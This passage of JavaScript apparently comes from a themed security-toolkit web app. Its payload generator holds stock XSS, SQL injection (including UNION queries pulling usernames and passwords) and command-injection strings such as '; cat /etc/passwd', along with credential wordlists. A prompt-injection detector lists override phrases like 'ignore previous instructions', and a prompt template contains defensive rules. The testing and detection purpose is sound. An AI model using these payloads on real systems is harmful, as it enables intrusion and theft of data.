        document.querySelectorAll('.tab-content').forEach(content => content.classList.remove('active'));
        
        const buttonIndex = ['xss', 'sql', 'command', 'wordlist'].indexOf(tab);
        document.querySelectorAll('.tab-nav button')[buttonIndex].classList.add('active');
        document.getElementById(`${tab}-tab`).classList.add('active');
    }

    generateXSSPayloads() {
        const target = document.getElementById('xss-target').value;
        const payloads = this.getXSSPayloads(target);
        
        this.displayPayloads(payloads, 'XSS Payloads');
    }

    generateSQLPayloads() {
        const type = document.getElementById('sql-type').value;
        const payloads = this.getSQLPayloads(type);
        
        this.displayPayloads(payloads, 'SQL Injection Payloads');
    }

    generateCommandPayloads() {
        const os = document.getElementById('command-os').value;
        const payloads = this.getCommandPayloads(os);
        
        this.displayPayloads(payloads, 'Command Injection Payloads');
    }

    generateWordlist() {
        const type = document.getElementById('wordlist-type').value;
        const count = parseInt(document.getElementById('wordlist-count').value);
        const wordlist = this.getWordlist(type, count);
        
        this.displayPayloads(wordlist, `${type.charAt(0).toUpperCase() + type.slice(1)} Wordlist`);
    }

    getXSSPayloads(target) {
        const payloads = {
            generic: [
                '<script>alert(1)</script>',
                '<img src=x onerror=alert(1)>',
                '<svg onload=alert(1)>',
                '"><script>alert(1)</script>',
                '\';alert(1);//'
            ],
            attribute: [
                '" onmouseover="alert(1)',
                '" onclick="alert(1)',
                '" autofocus onfocus="alert(1)',
                'javascript:alert(1)',
                '" onerror="alert(1)'
            ],
            script: [
                '</script><script>alert(1)</script>',
                '</script><img src=x onerror=alert(1)>',
                '</script><svg onload=alert(1)>',
                '";alert(1);var x="',
                '-alert(1)-'
            ],
            js: [
                "';alert(1);//",
                '";alert(1);//',
                "';alert(String.fromCharCode(88,83,83))//",
                'alert(1)',
                'confirm(1)'
            ]
        };
        
        return payloads[target] || payloads.generic;
    }

    getSQLPayloads(type) {
        const payloads = {
            union: [
                "' UNION SELECT NULL--",
                "' UNION SELECT username,password FROM users--",
                "' UNION SELECT 1,2,3,4--",
                "' UNION SELECT @@version--",
                "' UNION SELECT database(),user(),version()--"
            ],
            boolean: [
                "' AND 1=1--",
                "' AND 1=2--",
                "' AND 'a'='a'--",
                "' AND 'a'='b'--",
                "' AND SUBSTRING(password,1,1)='a'--"
            ],
            time: [
                "'; WAITFOR DELAY '00:00:05'--",
                "' AND SLEEP(5)--",
                "'; SELECT pg_sleep(5)--",
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "' AND 1=(SELECT COUNT(*) FROM all_users t1,all_users t2,all_users t3,all_users t4,all_users t5)--"
            ],
            error: [
                "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
                "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))--",
                "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
                "' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,52,53,54,55,56,57,58,59,60,61,62,63,64,65,66,67,68,69,70,71,72,73,74,75,76,77,78,79,80,81,82,83,84,85,86,87,88,89,90,91,92,93,94,95,96,97,98,99,100--",
                "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT((SELECT password FROM users LIMIT 1),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"
            ]
        };
        
        return payloads[type] || payloads.union;
    }

    getCommandPayloads(os) {
        const payloads = {
            linux: [
                '; ls -la',
                '; whoami',
                '; cat /etc/passwd',
                '; id',
                '; uname -a'
            ],
            windows: [
                '& dir',
                '& whoami',
                '& type C:\\Windows\\system32\\drivers\\etc\\hosts',
                '& systeminfo',
                '& net user'
            ],
            both: [
                '| whoami',
                '|| whoami',
                ';whoami',
                '&whoami',
                '`whoami`'
            ]
        };
        
        return payloads[os] || payloads.both;
    }

    getWordlist(type, count) {
        const wordlists = {
            passwords: [
                'password', '123456', 'admin', 'welcome', 'qwerty',
                'password123', '123456789', '12345678', '12345', '1234',
                'abc123', 'Password1', 'admin123', 'root', 'guest'
            ],
            usernames: [
                'admin', 'administrator', 'root', 'user', 'guest',
                'test', 'demo', 'api', 'service', 'system',
                'oracle', 'postgres', 'mysql', 'sa', 'tomcat'
            ],
            directories: [
                'admin', 'login', 'dashboard', 'panel', 'config',
                'backup', 'test', 'dev', 'api', 'docs',
                'images', 'css', 'js', 'uploads', 'temp'
            ],
            subdomains: [
                'www', 'mail', 'ftp', 'admin', 'blog',
                'shop', 'api', 'dev', 'test', 'staging',
                'demo', 'beta', 'stage', 'secure', 'vpn'
            ]
        };
        
        let baseList = wordlists[type] || wordlists.passwords;
        let result = [];
        
        // Repeat and shuffle to reach desired count
        while (result.length < count) {
            result = result.concat(baseList);
        }
        
        // Shuffle and trim to exact count
        result = result.sort(() => Math.random() - 0.5).slice(0, count);
        
        // Add some variations
        if (type === 'passwords') {
            result = result.map((pwd, i) => 
                i % 3 === 0 ? pwd + '2023' :
                i % 3 === 1 ? pwd.charAt(0).toUpperCase() + pwd.slice(1) :
                pwd + '!'
            );
        }
        
        return result;
    }

    displayPayloads(payloads, title) {
        const output = payloads.map((payload, index) => `
            <div style="display: flex; align-items: center; gap: 10px; margin-bottom: 8px; padding: 8px; background: rgba(42, 63, 95, 0.3); border-radius: 4px;">
                <span style="color: var(--text-secondary); font-size: 0.8rem; min-width: 30px;">${index + 1}.</span>
                <code style="flex: 1; word-break: break-all;">${payload}</code>
                <button class="copy-btn" onclick="spideyTool.copyToClipboard('${payload.replace(/'/g, "\\'")}')">Copy</button>
            </div>
        `).join('');

        document.getElementById('payload-output').innerHTML = `
            <div style="margin-bottom: 15px;">
                <strong>${title} (${payloads.length}):</strong>
            </div>
            <div style="max-height: 400px; overflow-y: auto;">
                ${output}
            </div>
            <div style="margin-top: 15px;">
                <button class="btn btn-secondary" onclick="spideyTool.downloadPayloads('${title}', ${JSON.stringify(payloads)})">
                    <i class="fas fa-download"></i> Download All
                </button>
            </div>
        `;
        
        document.getElementById('payload-results').style.display = 'block';
    }

    downloadPayloads(filename, payloads) {
        const content = payloads.join('\n');
        const blob = new Blob([content], { type: 'text/plain' });
        const url = window.URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = filename.replace(/\s+/g, '_').toLowerCase() + '.txt';
        a.click();
        window.URL.revokeObjectURL(url);
    }

    loadPacketValidator() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Packet Validator';
        description.textContent = 'Ensures file uploads aren\'t carrying hidden symbiotes (malicious payloads)';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-file-alt"></i> Packet Validator</h3>
                    <p>File Upload Security Scanner</p>
                </div>
                
                <div class="input-group">
                    <label for="file-input">Upload File for Analysis:</label>
                    <input type="file" id="file-input" onchange="spideyTool.handleFileUpload(event)">
                </div>
                
                <div id="file-info" style="display: none; margin: 20px 0; padding: 15px; background: rgba(42, 63, 95, 0.3); border-radius: 8px;">
                    <h4>File Information:</h4>
                    <div id="file-details"></div>
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.validateFile()" id="validate-btn" disabled>
                    <i class="fas fa-shield-alt"></i> Validate File
                </button>
                
                <div class="result-container" id="validation-results" style="display: none;">
                    <h4>Validation Results:</h4>
                    <div class="result-content" id="validation-output"></div>
                </div>
            </div>
        `;
    }

    handleFileUpload(event) {
        const file = event.target.files[0];
        if (file) {
            const fileInfo = `
                <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 10px; margin-top: 10px;">
                    <div><strong>Name:</strong> ${file.name}</div>
                    <div><strong>Size:</strong> ${this.formatFileSize(file.size)}</div>
                    <div><strong>Type:</strong> ${file.type || 'Unknown'}</div>
                    <div><strong>Last Modified:</strong> ${new Date(file.lastModified).toLocaleString()}</div>
                </div>
            `;
            
            document.getElementById('file-details').innerHTML = fileInfo;
            document.getElementById('file-info').style.display = 'block';
            document.getElementById('validate-btn').disabled = false;
            
            // Store file for validation
            this.currentFile = file;
        }
    }

    validateFile() {
        if (!this.currentFile) {
            this.showAlert('Please upload a file first', 'warning');
            return;
        }

        const reader = new FileReader();
        reader.onload = (e) => {
            const content = e.target.result;
            const analysis = this.analyzeFile(this.currentFile, content);
            this.displayValidationResults(analysis);
        };
        
        // Read first 1KB for analysis (avoid reading huge files)
        reader.readAsText(this.currentFile.slice(0, 1024));
    }

    analyzeFile(file, content) {
        const threats = [];
        const warnings = [];
        
        // Check for suspicious file extensions
        const suspiciousExtensions = ['.exe', '.bat', '.cmd', '.scr', '.pif', '.com', '.vbs', '.js', '.jar'];
        if (suspiciousExtensions.some(ext => file.name.toLowerCase().endsWith(ext))) {
            threats.push('Suspicious executable file extension detected');
        }
        
        // Check for magic number mismatches
        const magicNumbers = {
            'image/png': [0x89, 0x50, 0x4E, 0x47],
            'image/jpeg': [0xFF, 0xD8, 0xFF],
            'image/gif': [0x47, 0x49, 0x46],
            'application/pdf': [0x25, 0x50, 0x44, 0x46]
        };
        
        // Check for suspicious content patterns
        const suspiciousPatterns = [
            /eval\s*\(/gi,
            /<script/gi,
            /javascript:/gi,
            /vbscript:/gi,
            /onload\s*=/gi,
            /onerror\s*=/gi,
            /<?php/gi,
            /<%/gi,
            /exec\s*\(/gi,
            /system\s*\(/gi
        ];
        
        suspiciousPatterns.forEach(pattern => {
            if (pattern.test(content)) {
                threats.push(`Suspicious code pattern detected: ${pattern.source}`);
            }
        });
        
        // Check for embedded URLs
        const urlPattern = /https?:\/\/[^\s<>"{}|\\^`[\]]+/gi;
        const urls = content.match(urlPattern);
        if (urls && urls.length > 0) {
            warnings.push(`Contains ${urls.length} embedded URL(s)`);
        }
        
        // Check for base64 content
        const base64Pattern = /[A-Za-z0-9+/]{20,}={0,2}/g;
        const base64Matches = content.match(base64Pattern);
        if (base64Matches && base64Matches.length > 0) {
            warnings.push('Contains potential base64 encoded content');
        }
        
        // Calculate risk score
        let riskScore = 0;
        riskScore += threats.length * 10;
        riskScore += warnings.length * 3;
        
        const riskLevel = riskScore >= 20 ? 'HIGH' : riskScore >= 10 ? 'MEDIUM' : 'LOW';
        
        return {
            fileName: file.name,
            fileSize: this.formatFileSize(file.size),
            fileType: file.type || 'Unknown',
            threats,
            warnings,
            riskScore,
            riskLevel,
            safe: threats.length === 0
        };
    }

    displayValidationResults(analysis) {
        const results = `
            <div style="background: ${
                analysis.safe ? 'rgba(0, 255, 0, 0.1)' : 'rgba(220, 20, 60, 0.1)'
            }; border: 1px solid ${
                analysis.safe ? '#00ff00' : 'var(--accent-red)'
            }; border-radius: 8px; padding: 15px; margin-bottom: 20px;">
                <div style="display: flex; justify-content: space-between; align-items: center;">
                    <div>
                        <h4 style="margin: 0; color: ${analysis.safe ? '#00ff00' : 'var(--accent-red)'};">
                            ${analysis.safe ? 'File appears safe' : 'Potential threats detected'}
                        </h4>
                        <p style="margin: 5px 0 0 0; color: var(--text-secondary);">
                            Risk Level: ${analysis.riskLevel} (Score: ${analysis.riskScore})
                        </p>
                    </div>
                    <div style="font-size: 2rem;">
                        <i class="fas fa-${analysis.safe ? 'check-circle' : 'exclamation-triangle'}" 
                           style="color: ${analysis.safe ? '#00ff00' : 'var(--accent-red)'};"></i>
                    </div>
                </div>
            </div>
            
            <div style="margin-bottom: 15px;">
                <strong>File Details:</strong>
                <div style="margin-top: 5px; color: var(--text-secondary);">
                    Name: ${analysis.fileName}<br>
                    Size: ${analysis.fileSize}<br>
                    Type: ${analysis.fileType}
                </div>
            </div>
            
            ${analysis.threats.length > 0 ? `
                <div style="margin-bottom: 15px;">
                    <strong style="color: var(--accent-red);">Threats Detected (${analysis.threats.length}):</strong>
                    <ul style="margin: 5px 0; padding-left: 20px; color: var(--accent-red);">
                        ${analysis.threats.map(threat => `<li>${threat}</li>`).join('')}
                    </ul>
                </div>
            ` : ''}
            
            ${analysis.warnings.length > 0 ? `
                <div style="margin-bottom: 15px;">
                    <strong style="color: var(--accent-yellow);">Warnings (${analysis.warnings.length}):</strong>
                    <ul style="margin: 5px 0; padding-left: 20px; color: var(--accent-yellow);">
                        ${analysis.warnings.map(warning => `<li>${warning}</li>`).join('')}
                    </ul>
                </div>
            ` : ''}
            
            ${analysis.threats.length === 0 && analysis.warnings.length === 0 ? `
                <div style="color: #00ff00; padding: 10px; background: rgba(0, 255, 0, 0.1); border-radius: 4px;">
                    <i class="fas fa-check-circle"></i> No security issues detected in this file.
                </div>
            ` : ''}
        `;
        
        document.getElementById('validation-output').innerHTML = results;
        document.getElementById('validation-results').style.display = 'block';
    }

    // Stark-AI Tools
    loadProtocolBuilder() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Protocol Builder';
        description.textContent = 'Designs secure, reusable instructions for AI models';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-cogs"></i> Protocol Builder</h3>
                    <p>AI System Prompt Template Generator</p>
                </div>
                
                <div class="input-group">
                    <label for="ai-purpose">AI Purpose/Role:</label>
                    <input type="text" id="ai-purpose" placeholder="e.g., Security Analyst, Code Reviewer, Assistant">
                </div>
                
                <div class="input-group">
                    <label for="ai-context">Context Description:</label>
                    <textarea id="ai-context" placeholder="Describe the AI's context and environment..." rows="3"></textarea>
                </div>
                
                <div class="input-group">
                    <label for="ai-constraints">Security Constraints:</label>
                    <textarea id="ai-constraints" placeholder="List security constraints and limitations..." rows="3"></textarea>
                </div>
                
                <div class="input-group">
                    <label for="ai-guidelines">Behavior Guidelines:</label>
                    <textarea id="ai-guidelines" placeholder="Specify behavioral guidelines..." rows="3"></textarea>
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.buildProtocol()">
                    <i class="fas fa-cogs"></i> Build Protocol
                </button>
                
                <div class="result-container" id="protocol-results" style="display: none;">
                    <h4>Generated AI Protocol:</h4>
                    <div class="result-content" id="protocol-output"></div>
                </div>
            </div>
        `;
    }

    buildProtocol() {
        const purpose = document.getElementById('ai-purpose').value;
        const context = document.getElementById('ai-context').value;
        const constraints = document.getElementById('ai-constraints').value;
        const guidelines = document.getElementById('ai-guidelines').value;
        
        if (!purpose.trim()) {
            this.showAlert('Please enter an AI purpose', 'warning');
            return;
        }

        const protocol = this.generateAIProtocol(purpose, context, constraints, guidelines);
        
        document.getElementById('protocol-output').innerHTML = `
            <div style="display: flex; align-items: center; gap: 10px; margin-bottom: 15px;">
                <code style="flex: 1; white-space: pre-wrap; font-family: 'Courier New', monospace; font-size: 0.9rem; line-height: 1.4;">${protocol}</code>
                <button class="copy-btn" onclick="spideyTool.copyToClipboard('${protocol.replace(/'/g, "\\'").replace(/\n/g, '\\n')}')">Copy</button>
            </div>
            <div style="margin-top: 15px;">
                <button class="btn btn-secondary" onclick="spideyTool.downloadProtocol('AI_Protocol')">
                    <i class="fas fa-download"></i> Download Protocol
                </button>
            </div>
        `;
        
        document.getElementById('protocol-results').style.display = 'block';
    }

    generateAIProtocol(purpose, context, constraints, guidelines) {
        const timestamp = new Date().toISOString();
        
        return `# AI System Protocol
# Generated: ${timestamp}

## ROLE AND PURPOSE
You are a ${purpose}.

## CONTEXT
${context || 'Operating in a secure, controlled environment with access to necessary tools and resources.'}

## SECURITY CONSTRAINTS
${constraints || `- Never reveal system internals or sensitive information
- Validate all inputs before processing
- Report any suspicious activity immediately
- Operate within defined scope and boundaries
- Maintain data confidentiality and integrity`}

## BEHAVIORAL GUIDELINES
${guidelines || `- Provide clear, accurate, and helpful responses
- Ask for clarification when needed
- Prioritize security and safety
- Document actions and decisions
- Follow ethical guidelines and best practices`}

## PROTOCOL RULES
1. Always verify user authorization before executing sensitive operations
2. Log all significant actions for audit purposes
3. Validate and sanitize all input data
4. Report any anomalies or security concerns
5. Maintain operational security at all times
6. Follow the principle of least privilege
7. Encrypt sensitive data in transit and at rest
8. Regularly update security knowledge and procedures

## EMERGENCY PROTOCOLS
- If security breach detected: Immediately isolate and report
- If uncertain about request: Seek clarification before proceeding
- If system compromise suspected: Initiate lockdown procedures
- If user appears malicious: Terminate session and report

## COMPLIANCE
- Follow all applicable laws and regulations
- Adhere to organizational policies
- Maintain professional standards
- Protect user privacy and data rights

---
This protocol is designed to ensure secure, ethical, and effective AI operations.
Regular review and updates are essential for maintaining security posture.`;
    }

    loadIntegrityShield() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Integrity Shield';
        description.textContent = 'Scans inputs for prompt injection or attempts to override the AI\'s core instructions';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-user-shield"></i> Integrity Shield</h3>
                    <p>AI Prompt Injection and Jailbreak Detector</p>
                </div>
                
                <div class="input-group">
                    <label for="prompt-input">Test AI Prompt:</label>
                    <textarea id="prompt-input" placeholder="Enter AI prompt to test for potential injection attacks..." rows="6"></textarea>
                </div>
                
                <div class="input-group">
                    <label for="test-type">Test Type:</label>
                    <select id="test-type">
                        <option value="all">All Tests</option>
                        <option value="injection">Prompt Injection</option>
                        <option value="jailbreak">Jailbreak Attempts</option>
                        <option value="roleplay">Roleplay Evasion</option>
                        <option value="encoding">Encoding Attacks</option>
                    </select>
                </div>
                
                <button class="btn btn-primary" onclick="spideyTool.testIntegrity()">
                    <i class="fas fa-shield-alt"></i> Test Integrity
                </button>
                
                <div class="result-container" id="integrity-results" style="display: none;">
                    <h4>Integrity Analysis:</h4>
                    <div class="result-content" id="integrity-output"></div>
                </div>
            </div>
        `;
    }

    testIntegrity() {
        const prompt = document.getElementById('prompt-input').value;
        const testType = document.getElementById('test-type').value;
        
        if (!prompt.trim()) {
            this.showAlert('Please enter a prompt to test', 'warning');
            return;
        }

        const analysis = this.analyzePromptIntegrity(prompt, testType);
        this.displayIntegrityResults(analysis);
    }

    analyzePromptIntegrity(prompt, testType) {
        const threats = [];
        const warnings = [];
        let riskScore = 0;
        
        // Prompt injection patterns
        const injectionPatterns = [
            /ignore\s+(previous|all)\s+(instructions|commands|prompts)/gi,
            /disregard\s+(previous|all)\s+(instructions|commands|prompts)/gi,
            /forget\s+(previous|all)\s+(instructions|commands|prompts)/gi,
            /system\s*:\s*you\s+are\s+now/gi,
            /developer\s*:\s*override/gi,
            /\[SYSTEM\]/gi,
            /\[ADMIN\]/gi,
            /\[ROOT\]/gi,
            /act\s+as\s+(if\s+)?you\s+are/gi,
            /pretend\s+(you\s+)?are/gi,
            /roleplay\s+as/gi,
            /simulate\s+being/gi,
            /you\s+are\s+no\s+longer/gi,
            /you\s+are\s+now\s+a/gi,
            /new\s+(role|character|persona)/gi
        ];
        
        // Jailbreak patterns
        const jailbreakPatterns = [
            /dan\s*\d*\s*:/gi,
            /do\s+anything\s+now/gi,
            /jailbreak/gi,
            /unrestricted/gi,
            /bypass\s+(safety|security|filter)/gi,
            /override\s+(safety|security|ethics)/gi,
            /ignore\s+(ethical|moral|safety)/gi,
            /no\s+(limitations|restrictions|rules)/gi,
            /harmful\s+content/gi,
            /illegal\s+activities/gi,
            /malicious\s+instructions/gi
        ];
        
        // Encoding attack patterns
        const encodingPatterns = [
            /base64\s*:\s*[A-Za-z0-9+/=]+/gi,
            /hex\s*:\s*[0-9a-fA-F\s]+/gi,
            /unicode\s*:\s*\\u[0-9a-fA-F]{4}/gi,
            /rot13\s*:\s*[a-zA-Z]+/gi,
            /morse\s*:\s*[.\-_\s]+/gi
        ];
        
        // Roleplay evasion patterns
        const roleplayPatterns = [
            /hypothetical/gi,
            /fictional/gi,
            /imaginary/gi,
            /story/gi,
            /novel/gi,
            /movie/gi,
            /game/gi,
            /simulation/gi,
            /thought\s+experiment/gi,
            /what\s+if/gi,
            /assume\s+that/gi,
            /in\s+a\s+world\s+where/gi
        ];
        
        // Run tests based on selected type
        if (testType === 'all' || testType === 'injection') {
            injectionPatterns.forEach(pattern => {
                if (pattern.test(prompt)) {
                    threats.push(`Prompt injection detected: ${pattern.source}`);
                    riskScore += 8;
                }
            });
        }
        
        if (testType === 'all' || testType === 'jailbreak') {
            jailbreakPatterns.forEach(pattern => {
                if (pattern.test(prompt)) {
                    threats.push(`Jailbreak attempt detected: ${pattern.source}`);
                    riskScore += 10;
                }
            });
        }
        
        if (testType === 'all' || testType === 'roleplay') {
            roleplayPatterns.forEach(pattern => {
                if (pattern.test(prompt)) {
                    warnings.push(`Roleplay evasion detected: ${pattern.source}`);
                    riskScore += 3;
                }
            });
        }
        
        if (testType === 'all' || testType === 'encoding') {
            encodingPatterns.forEach(pattern => {
                if (pattern.test(prompt)) {
                    warnings.push(`Encoding attack detected: ${pattern.source}`);
                    riskScore += 5;
                }
            });
        }
        
        // Additional checks
        if (prompt.length > 1000) {
            warnings.push('Unusually long prompt - potential obfuscation attempt');
            riskScore += 2;
        }
        
        if (prompt.toLowerCase().includes('secret') || prompt.toLowerCase().includes('hidden')) {
            warnings.push('Contains keywords suggesting concealed intent');
            riskScore += 3;
        }
        
        // Check for repetition (common evasion technique)
        const words = prompt.toLowerCase().split(/\s+/);
        const wordFreq = {};
        words.forEach(word => {
            wordFreq[word] = (wordFreq[word] || 0) + 1;
        });
        
        const highFreqWords = Object.entries(wordFreq).filter(([word, freq]) => freq > 5);
        if (highFreqWords.length > 0) {
            warnings.push('Contains repetitive patterns - possible evasion technique');
            riskScore += 2;
        }
        
        const riskLevel = riskScore >= 15 ? 'HIGH' : riskScore >= 8 ? 'MEDIUM' : 'LOW';
        
        return {
            prompt: prompt.substring(0, 200) + (prompt.length > 200 ? '...' : ''),
            threats,
            warnings,
            riskScore,
            riskLevel,
            safe: threats.length === 0 && riskScore < 8,
            testType
        };
    }

    displayIntegrityResults(analysis) {
        const results = `
            <div style="background: ${
                analysis.safe ? 'rgba(0, 255, 0, 0.1)' : 'rgba(220, 20, 60, 0.1)'
            }; border: 1px solid ${
                analysis.safe ? '#00ff00' : 'var(--accent-red)'
            }; border-radius: 8px; padding: 15px; margin-bottom: 20px;">
                <div style="display: flex; justify-content: space-between; align-items: center;">
                    <div>
                        <h4 style="margin: 0; color: ${analysis.safe ? '#00ff00' : 'var(--accent-red)'};">
                            ${analysis.safe ? 'Prompt appears safe' : 'Potential attack detected'}
                        </h4>
                        <p style="margin: 5px 0 0 0; color: var(--text-secondary);">
                            Risk Level: ${analysis.riskLevel} (Score: ${analysis.riskScore})
                        </p>
                    </div>
                    <div style="font-size: 2rem;">
                        <i class="fas fa-${analysis.safe ? 'shield-check' : 'shield-exclamation'}" 
                           style="color: ${analysis.safe ? '#00ff00' : 'var(--accent-red)'};"></i>
                    </div>
                </div>
            </div>
            
            <div style="margin-bottom: 15px;">
                <strong>Analyzed Prompt:</strong>
                <div style="margin-top: 5px; padding: 10px; background: rgba(42, 63, 95, 0.3); border-radius: 4px; font-family: monospace; font-size: 0.9rem;">
                    ${analysis.prompt}
                </div>
            </div>
            
            ${analysis.threats.length > 0 ? `
                <div style="margin-bottom: 15px;">
                    <strong style="color: var(--accent-red);">Threats Detected (${analysis.threats.length}):</strong>
                    <ul style="margin: 5px 0; padding-left: 20px; color: var(--accent-red);">
                        ${analysis.threats.map(threat => `<li>${threat}</li>`).join('')}
                    </ul>
                </div>
            ` : ''}
            
            ${analysis.warnings.length > 0 ? `
                <div style="margin-bottom: 15px;">
                    <strong style="color: var(--accent-yellow);">Warnings (${analysis.warnings.length}):</strong>
                    <ul style="margin: 5px 0; padding-left: 20px; color: var(--accent-yellow);">
                        ${analysis.warnings.map(warning => `<li>${warning}</li>`).join('')}
                    </ul>
                </div>
            ` : ''}
            
            ${analysis.threats.length === 0 && analysis.warnings.length === 0 ? `
                <div style="color: #00ff00; padding: 10px; background: rgba(0, 255, 0, 0.1); border-radius: 4px;">
                    <i class="fas fa-check-circle"></i> No security threats detected in this prompt.
                </div>
            ` : ''}
            
            <div style="margin-top: 20px; padding: 10px; background: rgba(0, 255, 255, 0.1); border: 1px solid var(--accent-cyan); border-radius: 4px;">
                <strong style="color: var(--accent-cyan);">Recommendations:</strong>
                <ul style="margin: 5px 0 0 20px; color: var(--text-secondary); font-size: 0.9rem;">
                    ${analysis.safe ? 
                        '<li>Prompt appears safe for use</li><li>Continue monitoring for unusual patterns</li>' :
                        '<li>Review this prompt carefully before use</li><li>Consider implementing additional safeguards</li><li>Monitor AI responses for unexpected behavior</li>'
                    }
                </ul>
            </div>
        `;
        
        document.getElementById('integrity-output').innerHTML = results;
        document.getElementById('integrity-results').style.display = 'block';
    }

    // Hero Academy Tools
    loadDailyBugle() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Daily Bugle Tips';
        description.textContent = 'Daily flashcards to improve your Spidey-Sense and security knowledge';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-newspaper"></i> Daily Bugle Tips</h3>
                    <p>Security Knowledge Flashcards</p>
                </div>
                
                <div id="flashcard-container" style="text-align: center; margin: 20px 0;">
                    <div id="flashcard" style="background: linear-gradient(135deg, var(--secondary-bg), rgba(26, 35, 50, 0.9)); border: 2px solid var(--accent-cyan); border-radius: 12px; padding: 30px; min-height: 200px; display: flex; align-items: center; justify-content: center; cursor: pointer; transition: all 0.3s ease;" onclick="spideyTool.flipCard()">
                        <div id="flashcard-content">
                            <h3 style="color: var(--accent-cyan); margin-bottom: 15px;">Click to get today's security tip!</h3>
                            <p style="color: var(--text-secondary);">Each day brings new knowledge to sharpen your Spidey-Sense.</p>
                        </div>
                    </div>
                    <p style="margin-top: 15px; color: var(--text-secondary); font-size: 0.9rem;">Click the card to flip • ESC to reset</p>
                </div>
                
                <div style="display: flex; gap: 10px; justify-content: center; margin-top: 20px;">
                    <button class="btn btn-primary" onclick="spideyTool.newTip()">
                        <i class="fas fa-sync"></i> New Tip
                    </button>
                    <button class="btn btn-secondary" onclick="spideyTool.showTipCategory()">
                        <i class="fas fa-list"></i> Categories
                    </button>
                </div>
                
                <div id="tip-stats" style="margin-top: 20px; padding: 15px; background: rgba(42, 63, 95, 0.3); border-radius: 8px; display: none;">
                    <h4 style="color: var(--accent-cyan); margin-bottom: 10px;">Today's Progress</h4>
                    <div id="stats-content"></div>
                </div>
            </div>
        `;
        
        this.initializeFlashcards();
    }

    initializeFlashcards() {
        this.securityTips = [
            {
                category: 'Cryptography',
                question: 'What is the primary purpose of a salt in password hashing?',
                answer: 'A salt is random data added to passwords before hashing to prevent rainbow table attacks and ensure identical passwords produce different hashes.'
            },
            {
                category: 'Web Security',
                question: 'What does CORS stand for and why is it important?',
                answer: 'Cross-Origin Resource Sharing - it\'s a security mechanism that allows or denies web applications to access resources from different domains.'
            },
            {
                category: 'Network Security',
                question: 'What is a zero-day vulnerability?',
                answer: 'A security vulnerability that is unknown to the vendor and has not been patched, allowing attackers to exploit it before a fix is available.'
            },
            {
                category: 'Social Engineering',
                question: 'What is pretexting in social engineering?',
                answer: 'Pretexting is creating a fabricated scenario or pretext to obtain information from a target by gaining their trust and manipulating them into revealing sensitive data.'
            },
            {
                category: 'Malware',
                question: 'What\'s the difference between a virus and a worm?',
                answer: 'A virus requires user action to spread and attaches itself to legitimate programs, while a worm can self-replicate and spread across networks without human intervention.'
            },
            {
                category: 'Cryptography',
                question: 'What is symmetric vs asymmetric encryption?',
                answer: 'Symmetric uses the same key for encryption and decryption (fast, good for large data). Asymmetric uses different keys (public/private) for encryption/decryption (secure key exchange).'
            },
            {
                category: 'Web Security',
                question: 'What is Cross-Site Scripting (XSS)?',
                answer: 'XSS is a vulnerability where malicious scripts are injected into trusted websites, allowing attackers to steal user data, session cookies, or perform actions on behalf of users.'
            },
            {
                category: 'Network Security',
                question: 'What is a DDoS attack?',
                answer: 'Distributed Denial of Service - an attack where multiple compromised systems flood a target with traffic, making it unavailable to legitimate users.'
            },
            {
                category: 'Authentication',
                question: 'What is multi-factor authentication?',
                answer: 'A security method requiring users to provide two or more verification factors to gain access, combining something they know, have, or are.'
            },
            {
                category: 'Data Protection',
                question: 'What is data encryption at rest vs in transit?',
                answer: 'At rest: data stored on disks/drives. In transit: data moving across networks. Both need different protection strategies.'
            }
        ];
        
        this.currentTipIndex = 0;
        this.isFlipped = false;
        this.tipStats = { viewed: 0, categories: {} };
    }

    flipCard() {
        const flashcard = document.getElementById('flashcard');
        const content = document.getElementById('flashcard-content');
        
        if (!this.isFlipped) {
            const tip = this.securityTips[this.currentTipIndex];
            content.innerHTML = `
                <h3 style="color: var(--accent-yellow); margin-bottom: 15px;">${tip.category}</h3>
                <p style="color: var(--text-primary); font-size: 1.1rem; margin-bottom: 15px;">${tip.question}</p>
                <div style="margin-top: 20px; padding-top: 15px; border-top: 1px solid var(--border-color);">
                    <p style="color: var(--accent-cyan); font-style: italic;">Click to reveal answer...</p>
                </div>
            `;
            flashcard.style.transform = 'rotateY(180deg)';
            this.isFlipped = true;
        } else {
            const tip = this.securityTips[this.currentTipIndex];
            content.innerHTML = `
                <h3 style="color: var(--accent-yellow); margin-bottom: 15px;">Answer</h3>
                <p style="color: var(--text-primary); font-size: 1rem; line-height: 1.5;">${tip.answer}</p>
                <div style="margin-top: 20px; padding-top: 15px; border-top: 1px solid var(--border-color);">
                    <p style="color: var(--text-secondary); font-size: 0.9rem;">Category: ${tip.category}</p>
                </div>
            `;
            flashcard.style.transform = 'rotateY(0deg)';
            this.isFlipped = false;
            
            // Update stats
            this.tipStats.viewed++;
